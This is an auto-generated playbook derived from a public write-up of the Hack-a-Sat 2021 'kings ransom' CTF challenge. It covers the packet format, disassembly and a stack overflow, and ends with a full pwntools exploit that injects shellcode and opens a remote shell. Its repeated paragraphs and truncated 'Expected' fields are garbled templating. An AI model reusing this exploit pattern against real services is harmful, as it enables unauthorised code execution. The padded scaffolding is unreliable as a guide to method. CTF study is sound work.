# kings ransom

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5A5F17FE847A3F2B`
> Repository: pwning/public-writeup
> Original path: hackasat2021/kings-ransom/readme.md
> Source: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/hackasat2021/kings-ransom/readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** Hackasat 2021
**Difficulty:** 

## Description

A vulnerable service with your "bank account" information running on the target system. Too bad it has already been exploited by a piece of ransomware. The ransomware took over the target, encrypted some files on the file system, and resumed the executive loop. Follow the footsteps. We are provided with two files: challenge binary and libc.so.

## Concept

The background information gives us an important detail: this is a vulnerable service that can be exploited. We need to first find a way to exploit the service ourselves, then we can figure out what the attacker did post-exploitation. The main loops reads in a packet of data then calls a function pointer based on fields in the packet. The packet format is: The fn0 and fn1 fields determine which function pointer is called from the table. The 4x4 table contains 16 function pointers, which are set using set_fn at 0x4015DB. By looking at cross references to the table and to set_fn, we find that there are 8 possible functions: fn_0_0, fn_1_0, fn_1_1, fn_2_0, fn_2_1, fn_3_0, fn_3_3, and fn_default

## Objective

Reproduce the documented solution for kings ransom and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Analysis
- Analysis (command 2)
- Solution
- Solution (command 2)

## Tools

pwntools, file, radare2

## Phases

### analysis: Analysis

The background information gives us an important detail: this is a vulnerable service that can be exploited. We need to first find a way to exploit the service ourselves, then we can figure out what the attacker did post-exploitation. The main loops reads in a packet of data then calls a function pointer based on fields in the packet. The packet format is: The fn0 and fn1 fields determine which function pointer is called from the table. The 4x4 table contains 16 function pointers, which are set

Documented artifact:
struct pkt {
	uint8_t magic0;
	uint8_t magic1;
	uint16_t length;
	uint16_t cksum;
	uint8_t fn0;
	uint8_t fn1;
	uint8_t data[];
}

**Expected:** gives us an important detail: this is a vulnerable service that can be exploited.

### analysis: Analysis (command 2)

The background information gives us an important detail: this is a vulnerable service that can be exploited. We need to first find a way to exploit the service ourselves, then we can figure out what the attacker did post-exploitation. The main loops reads in a packet of data then calls a function pointer based on fields in the packet. The packet format is: The fn0 and fn1 fields determine which function pointer is called from the table. The 4x4 table contains 16 function pointers, which are set

Documented artifact:
0x0000000000000000:  F3 0F 1E FA                endbr64 
0x0000000000000004:  55                         push    rbp
0x0000000000000005:  48 89 E5                   mov     rbp, rsp
0x0000000000000008:  48 83 EC 30                sub     rsp, 0x30
0x000000000000000c:  B8 40 40 40 00             mov     eax, 0x404040
0x0000000000000011:  48 8B 00                   mov     rax, qword ptr [rax]
0x0000000000000014:  48 89 45 F8                mov     qword ptr [rbp - 8], rax
0x0000000000000018:  BA 30 11 11 00             mov     edx, 0x111130
0x000000000000001d:  48 8B 45 F8                mov     rax, qword ptr [rbp - 8]
0x0000000000000021:  48 29 D0                   sub     rax, rdx
0x0000000000000024:  48 89 45 F0                mov     qword ptr [rbp - 0x10], rax
0x0000000000000028:  48 8B 45 F8                mov     rax, qword ptr [rbp - 8]
0x000000000000002c:  48 89 45 E8                mov     qword ptr [rbp - 0x18], rax
0x0000000000000030:  BA 20 BA 11 00

**Expected:** gives us an important detail: this is a vulnerable service that can be exploited.

### exploitation: Solution

After looking through each of the functions that we can run, we notice that the decode_data function will blindly copy data into the destination buffer. While this function is usually called by a wrapper function that uses malloc to allocate a large enough buffer, fn_1_1 calls it directly. If we send a packet with a large amount of data, it will overflow the v5 stack array and we can control the return address. Exploitation is very simple. First we store some shellcode on the RWX page using fn_2

Documented artifact:
int __fastcall fn_1_1(pkt_t *a1)
{
  int v1; // xmm0_4
  int v2; // xmm0_4
  int v3; // xmm0_4
  int v5[3]; // [rsp+14h] [rbp-Ch] BYREF

  decode_data(a1, v5);
  *(float *)&v1 = 0.01 * *(float *)v5 + *(float *)&dword_404090;
  dword_404090 = v1;
  *(float *)&v2 = 0.01 * *(float *)&v5[1] + *(float *)&dword_404094;
  dword_404094 = v2;
  *(float *)&v3 = 0.01 * *(float *)&v5[2] + *(float *)&dword_404098;
  dword_404098 = v3;
  return 1;
}

**Expected:** return address.

### exploitation: Solution (command 2)

After looking through each of the functions that we can run, we notice that the decode_data function will blindly copy data into the destination buffer. While this function is usually called by a wrapper function that uses malloc to allocate a large enough buffer, fn_1_1 calls it directly. If we send a packet with a large amount of data, it will overflow the v5 stack array and we can control the return address. Exploitation is very simple. First we store some shellcode on the RWX page using fn_2

```text
from pwn import *
context.arch = 'amd64'
r = remote('wealthy-rock.satellitesabove.me', 5010)

r.recvuntil('Ticket please:\n')
r.sendline('ticket{...}')

r.recvuntil('Starting up Service on tcp:')
host, port = r.recvuntil(b'\n').strip().split(b':')

r2 = remote(host, int(port))

def cksum(s):
    x = 0x1d0f
    for c in s:
        x ^= c << 8
        for n in range(8):
            if x & 0x8000:
                x = (2 * x) ^ 0xa02b
            else:
                x = 2 * x
    return x & 0xffff

fn0 = 2
fn1 = 1
data = p16(0) + p16(64) + asm(shellcraft.amd64.linux.sh())
r2.send(p8(0x55) + p8(0xaa) + p16(len(data)) + p16(cksum(data)) + p8(fn0) + p8(fn1) + data)

fn0 = 1
fn1 = 1
data = b'A' * 12 + p64(0) + p64(0x12800000)
r2.send(p8(0x55) + p8(0xaa) + p16(len(data)) + p16(cksum(data)) + p8(fn0) + p8(fn1) + data)
r2.interactive()
```

**Expected:** return address.

## Source

- Repository: `pwning/public-writeup`
- Path: `hackasat2021/kings-ransom/readme.md`
- Commit: `f335f8e27289ab8cc74a0bb76006b4c852e37af5`
- URL: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/hackasat2021/kings-ransom/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
